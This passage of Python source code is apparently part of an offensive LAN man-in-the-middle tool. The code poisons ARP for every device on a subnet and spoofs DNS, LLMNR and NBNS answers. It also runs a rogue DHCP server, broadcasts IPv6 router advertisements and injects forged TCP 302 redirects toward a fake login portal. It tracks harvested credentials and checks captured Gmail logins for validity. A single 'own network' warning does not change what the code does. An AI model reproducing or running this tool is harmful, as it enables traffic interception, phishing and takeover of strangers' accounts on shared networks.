            self._dns_answer(pkt, q.qname, kind="AAAA")
            self.counters["dns_aaaa"] += 1
            with self._lock:
                v = self._victim_by_ip.get(pkt[IP].src)
                if v: v.dns_hits += 1
            self.session.record_dns(pkt[IP].src, qname, "AAAA")
            return
        if qtype != 1: return

        with self._lock:
            v = self._victim_by_ip.get(pkt[IP].src)
            if v: v.dns_hits += 1

        self._dns_answer(pkt, q.qname, kind="A")
        self.counters["dns_a"] += 1
        self.session.record_dns(pkt[IP].src, qname, "A")
        with self._dns_feed_lock:
            self._dns_feed.append((ts(), pkt[IP].src, qname, "A"))

        if self.ca and len(self.session.seen_hostnames) < 200:
            self.ca.pregen_async([qname])

        if is_probe:
            log_event(f"{C.YEL}PROBE-DNS{C.R} {pkt[IP].src:<15} "
                      f"{qname[:45]} → {self._dns_origin_ip()}")
        else:
            log_event(f"{C.YEL}DNS{C.R} {pkt[IP].src:<15} "
                      f"{qname[:50]:<52} → {self._dns_origin_ip()}")

    def _handle_dns_tcp(self, pkt) -> None:
        if DNS not in pkt or TCP not in pkt: return
        try:
            tcp = pkt[TCP]
            q = pkt[DNS].qd
            if not q: return
            if tcp.flags & 0x02:
                syn_ack = (Ether(src=self.my_mac, dst=pkt[Ether].src) /
                           IP(src=pkt[IP].dst, dst=pkt[IP].src) /
                           TCP(sport=53, dport=tcp.sport,
                               flags="SA", seq=1000, ack=tcp.seq + 1))
                sendp(syn_ack, iface=self.cfg.iface, verbose=False)
                self.counters["dns_tcp_synack"] += 1
                return
            if not tcp.payload: return
            reply_dns = DNS(id=pkt[DNS].id, qr=1, aa=1, rd=1, ra=1,
                            qd=q, an=DNSRR(rrname=q.qname, type="A",
                                           ttl=self.cfg.dns_ttl,
                                           rdata=self._dns_origin_ip()))
            payload = bytes(reply_dns)
            framed = len(payload).to_bytes(2, "big") + payload
            reply = (Ether(src=self.my_mac, dst=pkt[Ether].src) /
                     IP(src=pkt[IP].dst, dst=pkt[IP].src) /
                     TCP(sport=53, dport=tcp.sport,
                         flags="PA", seq=tcp.ack,
                         ack=tcp.seq + len(tcp.payload)) / Raw(framed))
            sendp(reply, iface=self.cfg.iface, verbose=False)
            self.counters["dns_tcp"] += 1
        except Exception:
            pass

    def _handle_llmnr(self, pkt) -> None:
        if DNS not in pkt or pkt[DNS].qr != 0: return
        q = pkt[DNS].qd
        if not q: return
        try:
            reply = (Ether(src=self.my_mac, dst=pkt[Ether].src) /
                     IP(src=pkt[IP].dst, dst=pkt[IP].src) /
                     UDP(sport=5355, dport=pkt[UDP].sport) /
                     DNS(id=pkt[DNS].id, qr=1, aa=1, rd=0, ra=0,
                         qd=pkt[DNS].qd,
                         an=DNSRR(rrname=q.qname, type="A",
                                  ttl=self.cfg.dns_ttl,
                                  rdata=self.my_ip)))
            sendp(reply, iface=self.cfg.iface, verbose=False)
            self.counters["llmnr"] += 1
            try:
                qname = q.qname.decode(errors="ignore").rstrip(".")
                self.session.record_dns(pkt[IP].src, qname, "LLMNR")
            except Exception:
                pass
        except Exception:
            pass

    def _handle_nbns(self, pkt) -> None:
        if UDP not in pkt or pkt[UDP].dport != 137: return
        if Raw not in pkt or IP not in pkt: return
        try:
            data = bytes(pkt[Raw])
            if len(data) < 50: return
            flags = int.from_bytes(data[2:4], "big")
            if flags & 0x8000: return
            tid = data[:2]
            name = data[12:12 + 32]
            resp = (tid + b"\x85\x00\x00\x00\x00\x01\x00\x00\x00\x00" +
                    name + b"\x00\x20\x00\x01" +
                    b"\x00\x04\x00\x00\x00\x3c\x00\x06\x00\x00" +
                    socket.inet_aton(self.my_ip))
            reply = (Ether(src=self.my_mac, dst=pkt[Ether].src) /
                     IP(src=pkt[IP].dst, dst=pkt[IP].src) /
                     UDP(sport=137, dport=pkt[UDP].sport) / Raw(resp))
            sendp(reply, iface=self.cfg.iface, verbose=False)
            self.counters["nbns"] += 1
        except Exception:
            pass

    def _dhcp_pool_next(self) -> Optional[str]:
        if self._dhcp_gen is None:
            base = ".".join(self.my_ip.split(".")[:3])
            self._dhcp_gen = (f"{base}.{i}" for i in range(200, 250))
        try:
            return next(self._dhcp_gen)
        except StopIteration:
            return None

    def _handle_dhcp(self, pkt) -> None:
        if not self.cfg.do_rogue_dhcp: return
        if BOOTP not in pkt or DHCP not in pkt: return
        opts = {o[0]: o for o in pkt[DHCP].options if isinstance(o, tuple)}
        mt = opts.get("message-type", (None, None))[1]
        if mt not in (1, 3): return
        offered = self._dhcp_pool_next()
        if not offered: return
        try:
            reply = (Ether(src=self.my_mac, dst=pkt[Ether].src) /
                     IP(src=self.my_ip, dst="255.255.255.255") /
                     UDP(sport=67, dport=68) /
                     BOOTP(op=2, yiaddr=offered, siaddr=self.my_ip,
                           chaddr=pkt[BOOTP].chaddr, xid=pkt[BOOTP].xid,
                           secs=0, flags=pkt[BOOTP].flags) /
                     DHCP(options=[
                         ("message-type", 2 if mt == 1 else 5),
                         ("server_id", self.my_ip),
                         ("router", self.my_ip),
                         ("name_server", self.my_ip),
                         ("lease_time", 600),
                         ("subnet_mask", "255.255.255.0"),
                         "end"]))
            sendp(reply, iface=self.cfg.iface, verbose=False)
            self.counters["dhcp"] += 1
            log_event(f"ROGUE DHCP → {pkt[Ether].src} got {offered}")
        except Exception:
            pass

    def _ra_loop(self) -> None:
        try:
            parts = self.my_mac.split(":")
            if len(parts) != 6:
                raise ValueError("bad mac")
            b0 = int(parts[0], 16) ^ 0x02
            eui = f"{b0:02x}{parts[1]}{parts[2]}ff:fe{parts[3]}{parts[4]}{parts[5]}"
            ll = f"fe80::{eui[0:4]}:{eui[4:8]}:{eui[8:12]}:{eui[12:16]}"
        except Exception:
            ll = "fe80::1"

        while not self._stop.is_set():
            try:
                ra = (Ether(src=self.my_mac, dst="33:33:00:00:00:01") /
                      IPv6(src=ll, dst="ff02::1") /
                      ICMPv6ND_RA(routerlifetime=1800,
                                  reachabletime=0,
                                  retranstimer=0) /
                      ICMPv6NDOptSrcLLAddr(lladdr=self.my_mac) /
                      ICMPv6NDOptPrefixInfo(prefixlen=64,
                                            prefix="fd00:dead:beef::",
                                            validlifetime=3600,
                                            preferredlifetime=1800))
                sendp(ra, iface=self.cfg.iface, verbose=False)
                self.counters["ra"] += 1
            except Exception as e:
                log(f"RA send failed: {e}", "warn", dedup=True)
            self._stop.wait(5)

    def _rescan_loop(self) -> None:
        if not self.cfg.subnet: return
        while not self._stop.is_set():
            if self._stop.wait(self.cfg.auto_rescan_interval):
                return
            try:
                net = ipaddress.IPv4Network(self.cfg.subnet, strict=False)
                if net.prefixlen < 22:
                    hosts = [str(ip) for ip in list(net.hosts())[:2048]]
                else:
                    hosts = [str(ip) for ip in net.hosts()]
                hosts = [h for h in hosts
                         if h not in (self.my_ip, self.gateway_ip)]
                if not hosts: continue
                ans, _ = srp(
                    Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=hosts),
                    timeout=3, iface=self.cfg.iface, verbose=False, retry=1,
                )
                new = 0
                for _, recv in ans:
                    ip = recv[ARP].psrc
                    with self._lock:
                        if ip in self._victim_by_ip:
                            continue
                        mac = recv[ARP].hwsrc
                        v = Victim(ip=ip, mac=mac, vendor=lookup_vendor(mac),
                                   source="rescan")
                        self.victims.append(v)
                        self._victim_by_ip[ip] = v
                    new += 1
                    log_event(f"NEW DEVICE: {ip} ({lookup_vendor(mac)})")
                    self._poison_new_victim(v)
                if new:
                    self.counters["new_devices"] += new
            except Exception:
                pass

    def _poison_new_victim(self, v: Victim) -> None:
        if not self.gateway_mac or not v.mac: return
        try:
            pkt = (Ether(src=self.my_mac, dst=v.mac) /
                   ARP(op=2, hwsrc=self.my_mac, psrc=self.gateway_ip,
                       hwdst=v.mac, pdst=v.ip))
            sendp(pkt, iface=self.cfg.iface, verbose=False, count=5, inter=0.1)
            self.counters["arp_sent"] += 5
        except Exception:
            pass

    def _dispatch(self, pkt) -> None:
        if self._stop.is_set(): return
        if Ether not in pkt: return
        self.counters["packets"] += 1

        if ARP in pkt:
            self._maybe_record_arp(pkt)

        if IP in pkt:
            src = pkt[IP].src
            with self._lock:
                v = self._victim_by_ip.get(src)
            if v:
                v.hits += 1
                eth_dst = (pkt[Ether].dst or "").lower()
                if (eth_dst == self.my_mac.lower()
                        and not eth_dst.startswith("ff:")
                        and not v.arp_verified):
                    v.arp_verified = True
                    self.counters["arp_verified"] += 1

        if self.cfg.do_dns:
            try:
                if UDP in pkt and DNS in pkt:
                    dport = pkt[UDP].dport
                    if dport == 53:
                        self._handle_dns(pkt)
                    elif dport == 5355 and self.cfg.do_llmnr:
                        self._handle_llmnr(pkt)
                elif TCP in pkt and DNS in pkt:
                    if pkt[TCP].dport == 53:
                        self._handle_dns_tcp(pkt)
            except Exception:
                pass

        if self.cfg.do_nbns and UDP in pkt and pkt[UDP].dport == 137:
            self._handle_nbns(pkt)

        if self.cfg.do_icmp_echo_spoof and ICMP in pkt:
            self._icmp_echo_spoof(pkt)

        if self.cfg.do_rogue_dhcp and UDP in pkt and pkt[UDP].dport == 67:
            self._handle_dhcp(pkt)

    def _maybe_record_arp(self, pkt) -> None:
        if ARP not in pkt: return
        a = pkt[ARP]
        if a.psrc and a.hwsrc and a.psrc != "0.0.0.0":
            self._mac_cache[a.psrc] = a.hwsrc

    def _status_loop(self) -> None:
        last_len = 0
        while not self._stop.is_set():
            self._stop.wait(1.0)
            if self._stop.is_set(): return
            el = int(time.time() - self.start_time)
            with self._lock:
                vic = len(self.victims)
                verified = sum(1 for v in self.victims if v.arp_verified)
            creds = len(self.session.credentials)
            gv = self.session.gmail_validator
            gv_valid = sum(1 for r in gv.results if r["verdict"] == "VALID") if gv else 0
            dns_total = self.counters["dns_a"] + self.counters["dns_aaaa"]
            syn_total = self.counters.get("syn_injected", 0)
            plain = (
                f"  [{el:>5}s]"
                f" pkts={self.counters['packets']:>7}"
                f" arp={self.counters['arp_sent']:>7}"
                f" dns={dns_total:>5}"
                f" syn={syn_total:>4}"
                f" vic={vic}({verified}✓)"
                f" creds={creds}"
                f" gmail={gv_valid}"
            )
            line = (
                f"\r  {C.D}[{el:>5}s]"
                f" pkts={self.counters['packets']:>7}"
                f" arp={self.counters['arp_sent']:>7}"
                f" {C.YEL}dns={dns_total:>5}{C.D}"
                f" {C.RED}syn={syn_total:>4}{C.D}"
                f" vic={vic}({verified}✓)"
                f" creds={creds}"
                f" {C.GRN}gmail={gv_valid}{C.R}"
            )
            pad = " " * max(0, last_len - len(plain))
            sys.stdout.write(line + pad)
            sys.stdout.flush()
            last_len = len(plain)

    def run(self) -> None:
        if not self.gateway_mac:
            log(f"Gateway {self.gateway_ip} MAC unknown — ARP poison will fail",
                "error")
            if not confirm("Continue anyway?", default=False):
                return

        self._print_plan()
        self._gratuitous_burst_all()

        threads = [threading.Thread(target=self._arp_loop, daemon=True)]
        threads.append(threading.Thread(target=self._startup_burst_loop,
                                         daemon=True))
        threads.append(threading.Thread(target=self._dns_flush_loop, daemon=True))
        if self.cfg.auto_enforce:
            threads.append(threading.Thread(target=self._enforce_loop,
                                             daemon=True))
        if self.cfg.do_ipv6_ra:
            threads.append(threading.Thread(target=self._ra_loop, daemon=True))
        if self.cfg.subnet:
            threads.append(threading.Thread(target=self._rescan_loop,
                                             daemon=True))
        if sys.stdout.isatty():
            threads.append(threading.Thread(target=self._status_loop,
                                             daemon=True))
        for t in threads:
            t.start()

        if self.cfg.syn_inject:
            self.syn_injector = SynInjector(
                iface=self.cfg.iface,
                my_mac=self.my_mac,
                my_ip=self.my_ip,
                victims=self._victim_by_ip,
                victim_macs=self._mac_cache,
                victims_lock=self._lock,
                portal_host=self.gateway_ip or self.my_ip,
                portal_port=self.cfg.http_port,
                counters=self.counters,
            )
            self.syn_injector.start()

        def verify_later():
            if self._stop.wait(3.0):
                return
            if self.counters["arp_verified"] == 0:
                self.arp_working = False
                if is_wireless(self.cfg.iface):
                    print()
                    log("⚠ No victim has routed traffic through us in 3 s.",
                        "warn")
                    log("  Likely causes on Wi-Fi:", "warn")
                    log("   · AP client isolation enabled (very common)", "warn")
                    log("   · 802.11w / PMF blocking forged ARP", "warn")
                    log("   · Victims on different VLAN", "warn")
                    print()
                else:
                    log("⚠ ARP poison not effective — victims not "
                        "routing through us.", "warn")
            else:
                self.arp_working = True

        v_thread = threading.Thread(target=verify_later, daemon=True)
        v_thread.start()

        bpf = self._build_bpf()

        try:
            sniff(iface=self.cfg.iface, filter=bpf, prn=self._dispatch,
                  store=False, stop_filter=lambda _: self._stop.is_set())
        except KeyboardInterrupt:
            pass
        except Exception as e:
            log(f"Sniff error: {e}", "error")
        finally:
            self._stop.set()
            self._dns_out_stop.set()
            print()
            if self.syn_injector:
                self.syn_injector.stop()
            for _ in range(self._arp_workers):
                try:
                    self._arp_q.put_nowait(None)
                except Exception:
                    pass
            for t in threads:
                try: t.join(timeout=2)
                except Exception: pass
            try: v_thread.join(timeout=2)
            except Exception: pass
            self._restore_arp()
            self._print_summary()

    def _build_bpf(self) -> str:
        parts = ["arp", "icmp", "udp port 53", "tcp port 53",
                 "udp port 5355", "udp port 137",
                 "tcp port 80", "tcp port 443"]
        if self.cfg.do_rogue_dhcp:
            parts.append("udp port 67")
        return " or ".join(parts)

    def _restore_arp(self) -> None:
        if not self.gateway_mac: return
        with self._lock:
            victims = [v for v in self.victims if v.mac]
        if not victims: return
        log(f"Restoring ARP for {len(victims)} devices...", "info")
        for _ in range(3):
            pkts = []
            for v in victims:
                try:
                    pkts.append(Ether(src=self.gateway_mac, dst=v.mac) /
                                ARP(op=2, hwsrc=self.gateway_mac,
                                    psrc=self.gateway_ip,
                                    hwdst=v.mac, pdst=v.ip))
                    pkts.append(Ether(src=v.mac, dst=self.gateway_mac) /
                                ARP(op=2, hwsrc=v.mac, psrc=v.ip,
                                    hwdst=self.gateway_mac, pdst=self.gateway_ip))
                except Exception:
                    continue
            if pkts:
                try:
                    sendp(pkts, iface=self.cfg.iface, verbose=False)
                except Exception:
                    pass
            time.sleep(0.3)
        try:
            sendp(Ether(src=self.gateway_mac, dst="ff:ff:ff:ff:ff:ff") /
                  ARP(op=2, hwsrc=self.gateway_mac, psrc=self.gateway_ip,
                      hwdst="ff:ff:ff:ff:ff:ff", pdst=self.gateway_ip),
                  iface=self.cfg.iface, verbose=False, count=3)
        except Exception:
            pass
        log("ARP restored.", "ok")

    def _print_plan(self) -> None:
        section("HIJACKER ACTIVE")
        print(f"  {C.B}Interface :{C.R} {self.cfg.iface}"
              f"{' (wireless)' if is_wireless(self.cfg.iface) else ''}")
        print(f"  {C.B}Your IP   :{C.R} {self.my_ip}")
        print(f"  {C.B}Gateway   :{C.R} {self.gateway_ip}  ({self.gateway_mac or '?'})")
        print(f"  {C.B}Victims   :{C.R} {len(self.victims)}")
        print(f"  {C.B}Profile   :{C.R} {self.cfg.profile}")
        portal_meta = PORTALS.get(self.cfg.portal_key, {})
        print(f"  {C.B}Portal    :{C.R} {portal_meta.get('name','?')}")
        print(f"  {C.B}{C.GRN}Captive   :{C.R} "
              f"DNS answers → {self._dns_origin_ip()}  "
              f"(OS popup trigger)")
        if portal_meta.get("validate_google"):
            print(f"  {C.B}{C.GRN}Validator :{C.R} Gmail credential check enabled")
        vecs = ["ARP"]
        if self.cfg.do_dns:            vecs.append("DNS")
        if self.cfg.syn_inject:        vecs.append("SYN-302")
        if self.cfg.do_llmnr:          vecs.append("LLMNR")
        if self.cfg.do_nbns:           vecs.append("NBNS")
        if self.cfg.do_icmp_echo_spoof: vecs.append("ICMP-echo")
        print(f"  {C.B}Vectors   :{C.R} {' + '.join(vecs)}")
        print(f"  {C.B}ARP pool  :{C.R} {self._arp_workers} workers, "
              f"burst {self.cfg.startup_burst_seconds}s")
        print(f"  {C.B}HTTP port :{C.R} 80 → :{self.cfg.http_port}")
        print(f"  {C.B}HTTPS port:{C.R} 443 → :{self.cfg.https_port}")
        print(f"  {C.B}DNS TTL   :{C.R} {self.cfg.dns_ttl}s")
        print(f"  {C.D}Press Ctrl+C once to stop.{C.R}")
        section_end()

    def _print_summary(self) -> None:
        el = time.time() - self.start_time
        with self._lock:
            verified = sum(1 for v in self.victims if v.arp_verified)
            total = len(self.victims)

        section("HIJACKER SUMMARY")
        print(f"  {C.B}Duration           :{C.R} {el:.1f}s")
        print(f"  {C.B}Packets observed   :{C.R} {self.counters['packets']:,}")
        print(f"  {C.B}ARP frames sent    :{C.R} {self.counters['arp_sent']:,} "
              f"({self.arp_rounds} rounds)")
        print(f"  {C.B}Victims verified   :{C.R} {verified} / {total}")

        if verified == 0 and total > 0:
            print(f"  {C.RED}{C.B}⚠ ARP spoof did NOT work{C.R}")
            if is_wireless(self.cfg.iface):
                print(f"  {C.YEL}Likely cause: AP client isolation or 802.11w PMF.{C.R}")

        print(f"  {C.B}{C.YEL}DNS A hijacked     :{C.R} "
              f"{C.YEL}{self.counters['dns_a']:,}{C.R}")
        print(f"  {C.B}{C.YEL}DNS AAAA hijacked  :{C.R} "
              f"{C.YEL}{self.counters['dns_aaaa']:,}{C.R}")
        if self.counters.get("syn_injected"):
            print(f"  {C.B}{C.RED}SYN 302 injected   :{C.R} "
                  f"{C.RED}{self.counters['syn_injected']:,}{C.R}")

        gv = self.session.gmail_validator
        if gv and gv.results:
            print(f"\n  {C.B}{C.GRN}Gmail validations{C.R} ({len(gv.results)})")
            by_verdict = Counter(r["verdict"] for r in gv.results)
            for verdict, n in by_verdict.most_common():
                print(f"    {verdict:<10} {n:>4}")
            for r in gv.results[-20:]:
                badge = {
                    "VALID": f"{C.GRN}✔ VALID",
                    "2FA": f"{C.YEL}🔐 2FA",
                    "EMAIL_OK": f"{C.CYN}ℹ EXISTS",
                    "INVALID": f"{C.RED}✘ WRONG",
                    "RATE": f"{C.MAG}⏳ RATE",
                    "UNKNOWN": f"{C.D}? UNKN",
                }.get(r["verdict"], r["verdict"])
                print(f"    {C.D}{r['time']}{C.R} {r['email']:<32} {badge}{C.R}")

        with self._dns_feed_lock:
            feed = list(self._dns_feed)
        if feed:
            print(f"\n  {C.B}{C.YEL}Last DNS hijacks{C.R}")
            for t, ip, domain, qt in feed[-self.DNS_FEED_SIZE:]:
                print(f"    {C.D}{t}{C.R} {C.CYN}{ip:<16}{C.R} "
                      f"{qt:<5} {domain[:50]}")
        section_end()

# ═════════════════════════════════════════════════════════════════════
# SYN INJECTOR
# ═════════════════════════════════════════════════════════════════════

class SynInjector:
    MAX_WORKERS = 16

    def __init__(self, iface: str, my_mac: str, my_ip: str,
                 victims: dict, victim_macs: dict, victims_lock,
                 portal_host: str, portal_port: int,
                 counters: Counter) -> None:
        self.iface = iface
        self.my_mac = my_mac
        self.my_ip = my_ip
        self.victims = victims
        self.victim_macs = victim_macs
        self.victims_lock = victims_lock
        self.portal_host = portal_host
        self.portal_port = portal_port
        self.counters = counters
        self._stop = threading.Event()
        self._seq_seed = random.randint(1000, 2**31 - 100000)
        self._lock = threading.Lock()
        self._last_inject: dict[str, float] = {}
        self._pool = ThreadPoolExecutor(max_workers=self.MAX_WORKERS,
                                         thread_name_prefix="syninj")
        self._inflight: set = set()
        self._inflight_lock = threading.Lock()

    def _is_victim(self, ip: str) -> bool:
        with self.victims_lock:
            return ip in self.victims

    def _get_victim_mac(self, ip: str) -> Optional[str]:
        cached = self.victim_macs.get(ip)
        if cached:
            return cached
        mac = ip_to_mac(ip)
        if mac:
            self.victim_macs[ip] = mac
        return mac

    def _build_302(self) -> bytes:
        location = f"http://{self.portal_host}:{self.portal_port}/portal"
        body = (f"<!doctype html><html><head><meta charset='utf-8'>"
                f"<meta http-equiv='refresh' content='0;url={location}'>"
                f"<title>Redirecting</title></head>"
                f"<body><a href='{location}'>Continue</a></body></html>")
        body_bytes = body.encode()
        resp = (
            "HTTP/1.1 302 Found\r\n"
            f"Location: {location}\r\n"
            "Cache-Control: no-store, no-cache, must-revalidate\r\n"
            "Pragma: no-cache\r\n"
            "Connection: close\r\n"
            "Content-Type: text/html; charset=utf-8\r\n"
            f"Content-Length: {len(body_bytes)}\r\n"
            "X-Content-Type-Options: nosniff\r\n"
            "\r\n"
        ).encode() + body_bytes
        return resp

    def _inject(self, pkt) -> None:
        try:
            if IP not in pkt or TCP not in pkt or Ether not in pkt:
                return
            tcp = pkt[TCP]
            ip = pkt[IP]
            if tcp.flags & 0x02 == 0: return
            if tcp.flags & 0x10: return
            src = ip.src
            if not self._is_victim(src):
                return
            dport = tcp.dport
            if dport not in (80, 443):
                return

            now = time.time()
            last = self._last_inject.get(src, 0)
            if now - last < 0.5:
                return
            self._last_inject[src] = now

            key = (src, dport, tcp.sport)
            with self._inflight_lock:
                if key in self._inflight:
                    return
                self._inflight.add(key)
            try:
                self._pool.submit(self._do_inject, pkt, key)
            except Exception:
                with self._inflight_lock:
                    self._inflight.discard(key)
        except Exception as e:
            log(f"SYN dispatch failed: {e}", "warn", dedup=True)

    def _do_inject(self, pkt, key) -> None:
        try:
            tcp = pkt[TCP]
            ip = pkt[IP]
            src = ip.src
            dport = tcp.dport
            sport = tcp.sport & 0xffff

            vmac = self._get_victim_mac(src)
            if not vmac:
                return

            with self._lock:
                server_seq = self._seq_seed & 0xffffffff
                self._seq_seed = (self._seq_seed + 0x10000) & 0xffffffff

            client_isn = tcp.seq & 0xffffffff

            syn_ack = (Ether(src=self.my_mac, dst=vmac) /
                       IP(src=ip.dst, dst=src) /
                       TCP(sport=dport, dport=sport,
                           flags="SA",
                           seq=server_seq,
                           ack=(client_isn + 1) & 0xffffffff,
                           window=64240))
            sendp(syn_ack, iface=self.iface, verbose=False)

            time.sleep(0.003)

            payload = self._build_302()
            http_pkt = (Ether(src=self.my_mac, dst=vmac) /
                        IP(src=ip.dst, dst=src) /
                        TCP(sport=dport, dport=sport,
                            flags="PA",
                            seq=(server_seq + 1) & 0xffffffff,
                            ack=(client_isn + 1) & 0xffffffff,
                            window=64240) /
                        Raw(payload))
            sendp(http_pkt, iface=self.iface, verbose=False)

            fin = (Ether(src=self.my_mac, dst=vmac) /
                   IP(src=ip.dst, dst=src) /
                   TCP(sport=dport, dport=sport,
                       flags="FA",
                       seq=(server_seq + 1 + len(payload)) & 0xffffffff,
                       ack=(client_isn + 1) & 0xffffffff,
                       window=64240))
            sendp(fin, iface=self.iface, verbose=False)

            self.counters["syn_injected"] += 1
            log_event(f"{C.RED}SYN-302{C.R} {src:<15} :{dport} → portal")
        except Exception as e:
            log(f"SYN inject failed: {e}", "warn", dedup=True)
        finally:
            with self._inflight_lock:
                self._inflight.discard(key)

    def _loop(self) -> None:
        bpf = ("tcp and (port 80 or port 443) and "
               "(tcp[tcpflags] & tcp-syn != 0) and "
               "(tcp[tcpflags] & tcp-ack == 0)")
        try:
            sniff(iface=self.iface, filter=bpf, prn=self._inject,
                  store=False, stop_filter=lambda _: self._stop.is_set())
        except KeyboardInterrupt:
            pass
        except Exception as e:
            log(f"SynInjector sniff error: {e}", "warn", dedup=True)

    def start(self) -> None:
        threading.Thread(target=self._loop, daemon=True).start()

    def stop(self) -> None:
        self._stop.set()
        try:
            self._pool.shutdown(wait=False, cancel_futures=True)
        except Exception:
            pass

# ═════════════════════════════════════════════════════════════════════
# DISCOVERY
# ═════════════════════════════════════════════════════════════════════

class Discovery:
    def __init__(self, iface: str, subnet: Optional[str]) -> None:
        self.iface = iface_name(iface)
        self.subnet = subnet
        self.my_ip = get_iface_ip(iface)

    def arp_scan(self, timeout: int = 4) -> list[Victim]:
        if not self.subnet: return []
        try:
            net = ipaddress.IPv4Network(self.subnet, strict=False)
        except Exception:
            return []
        if net.prefixlen < 22:
            hosts = [str(ip) for ip in list(net.hosts())[:2048]]
        else:
            hosts = [str(ip) for ip in net.hosts()]
        hosts = [h for h in hosts if h != self.my_ip]
        print(f"  {C.CYN}▸{C.R} ARP scanning {len(hosts)} addresses...",
              end="", flush=True)
        try:
            ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=hosts),
                         timeout=timeout, iface=self.iface,
                         verbose=False, retry=1)
            print(f" {C.GRN}{len(ans)} replies{C.R}")
        except Exception as e:
            print(f" {C.RED}failed{C.R}")
            log(f"ARP scan failed: {e}", "warn", dedup=True)
            return []
        return [Victim(ip=recv[ARP].psrc, mac=recv[ARP].hwsrc,
                       vendor=lookup_vendor(recv[ARP].hwsrc),
                       source="arp") for _, recv in ans]

    def passive(self, duration: int = 6) -> list[Victim]:
        print(f"  {C.CYN}▸{C.R} Passive discovery for {duration}s...",
              end="", flush=True)
        found: dict[str, Victim] = {}
        def handle(pkt):
            try:
                if ARP in pkt:
                    a = pkt[ARP]
                    for ip, mac in ((a.psrc, a.hwsrc), (a.pdst, a.hwdst)):
                        if (ip and mac and ip != "0.0.0.0"
                                and mac != "00:00:00:00:00:00"
                                and not ip.startswith(("224.", "239.", "255."))):
                            if ip not in found:
                                found[ip] = Victim(
                                    ip=ip, mac=mac,
                                    vendor=lookup_vendor(mac),
                                    source="passive")
                elif IP in pkt:
                    for ip in (pkt[IP].src, pkt[IP].dst):
                        if (ip and ip not in found
                                and not ip.startswith(("224.", "239.", "255.", "0."))):
                            found[ip] = Victim(ip=ip, source="passive")
            except Exception:
                pass
        try:
            sniff(iface=self.iface, prn=handle, store=False, timeout=duration)
        except Exception:
            pass
        print(f" {C.GRN}{len(found)} seen{C.R}")
        return list(found.values())

    def full(self) -> list[Victim]:
        section("DEVICE DISCOVERY")
        if self.subnet:
            print(f"  {C.B}Subnet :{C.R} {C.CYN}{self.subnet}{C.R}")
        found: dict[str, Victim] = {v.ip: v for v in self.arp_scan()}
        for v in self.passive():
            found.setdefault(v.ip, v)
        found.pop(self.my_ip, None)
        section_end()
        return list(found.values())

# ═════════════════════════════════════════════════════════════════════
# APP
# ═════════════════════════════════════════════════════════════════════

CONFIG_PATH = Path("sessions") / "last_config.json"


class App:
    def __init__(self) -> None:
        self.cfg = Config()
        self.cfg.iface = iface_name(conf.iface)
        self.session: Optional[Session] = None
        self.tuner = SystemTuner()
        self.ca: Optional[CertAuthority] = None
        self.sink: Optional[TCPSink] = None
        self._cleanup_done = False
        self._facts_cache: Optional[tuple[float, tuple]] = None
        atexit.register(self._cleanup)

    def _refresh_interface_facts(self, force: bool = False) -> None:
        now = time.time()
        if (not force and self._facts_cache is not None
                and now - self._facts_cache[0] < 2.0):
            ip, mac, gw, sub = self._facts_cache[1]
            self.cfg.my_ip = ip
            self.cfg.my_mac = mac
            self.cfg.gateway_ip = gw
            self.cfg.subnet = sub
            return
        ip = get_iface_ip(self.cfg.iface)
        mac = get_iface_mac(self.cfg.iface)
        gw = guess_gateway() or ""
        sub = get_iface_subnet(self.cfg.iface) or ""
        self.cfg.my_ip = ip
        self.cfg.my_mac = mac
        self.cfg.gateway_ip = gw
        self.cfg.subnet = sub
        self._facts_cache = (now, (ip, mac, gw, sub))

    def _cleanup(self) -> None:
        if self._cleanup_done: return
        self._cleanup_done = True
        try: self.tuner.remove_all()
        except Exception: pass
        if self.sink:
            try: self.sink.stop()
            except Exception: pass
        if self.session:
            try: self.session.close()
            except Exception: pass

    def run_full_lan(self) -> None:
        self._refresh_interface_facts(force=True)
        cfg = self.cfg

        banner()
        section("FULL-LAN MITM — CAPTIVE POPUP v16.0")
        print(f"  {C.YEL}⚠ Poisons every device on the subnet.")
        print(f"  Only use on YOUR OWN network.{C.R}")
        if is_wireless(cfg.iface):
            print(f"  {C.YEL}⚠ Interface is wireless — AP isolation "
                  f"may prevent ARP spoofing.{C.R}")
        section_end()

        if not cfg.gateway_ip:
            cfg.gateway_ip = ask("Gateway IP", default="192.168.1.1") or ""

        print(f"  {C.B}Interface :{C.R} {cfg.iface}")
        print(f"  {C.B}Your IP   :{C.R} {cfg.my_ip}")
        print(f"  {C.B}Gateway   :{C.R} {cfg.gateway_ip}")
        print(f"  {C.B}Subnet    :{C.R} {cfg.subnet or '(auto)'}\n")

        if not SystemTuner.forwarding_enabled():
            log("IP forwarding DISABLED", "warn")
            if confirm("Enable now?", default=True):
                self.tuner.enable_forwarding()
                log("Enabled.", "ok")
        SystemTuner.flush_arp_cache()

        section("STEP 1 — PORTAL DESIGN")
        key = select_portal()
        section_end()
        if not key: return
        cfg.portal_key = key

        section("STEP 2 — ATTACK PROFILE")
        for name, p in PROFILES.items():
            desc = ", ".join(f"{k}={v}" for k, v in p.items())
            print(f"    {C.B}[{name}]{C.R}  {C.D}{desc}{C.R}")
        profile = (ask("Profile", default="balanced") or "balanced").lower()
        if profile not in PROFILES:
            profile = "balanced"
        apply_profile(cfg, profile)
        log(f"Profile: {profile}", "ok")
        section_end()

        section("STEP 3 — DISCOVERY")
        if not confirm("Scan subnet?", default=True):
            section_end()
            return
        victims = Discovery(cfg.iface, cfg.subnet).full()
        section_end()
        if not victims:
            log("No devices found.", "error")
            time.sleep(1.5)
            return

        print()
        print(f"  {C.B}{C.WHT}FOUND ({len(victims)}):{C.R}")
        for i, v in enumerate(victims, 1):
            print(f"    {i:<4} {C.CYN}{v.ip:<17}{C.R} "
                  f"{C.D}{(v.mac or 'unknown'):<19}{C.R} "
                  f"{C.GRN}{v.vendor}{C.R}")

        section("STEP 4 — SCOPE")
        cfg.http_port = int(ask("HTTP portal port", default=str(cfg.http_port)) or cfg.http_port)
        cfg.https_port = int(ask("HTTPS portal port", default=str(cfg.https_port)) or cfg.https_port)
        cfg.hijack_http = confirm("Hijack HTTP (port 80)?", default=True)
        cfg.hijack_https = confirm("Hijack HTTPS (port 443)?", default=True)
        cfg.sink_other_tcp = confirm("Fast-RST other TCP ports?", default=True)
        cfg.block_dot = confirm("Block DoT (853) & DoH?", default=True)
        cfg.block_doh = cfg.block_dot
        cfg.auto_enforce = confirm(
            "Auto-redirect enforcement (re-poison every few seconds)?",
            default=True)
        print()
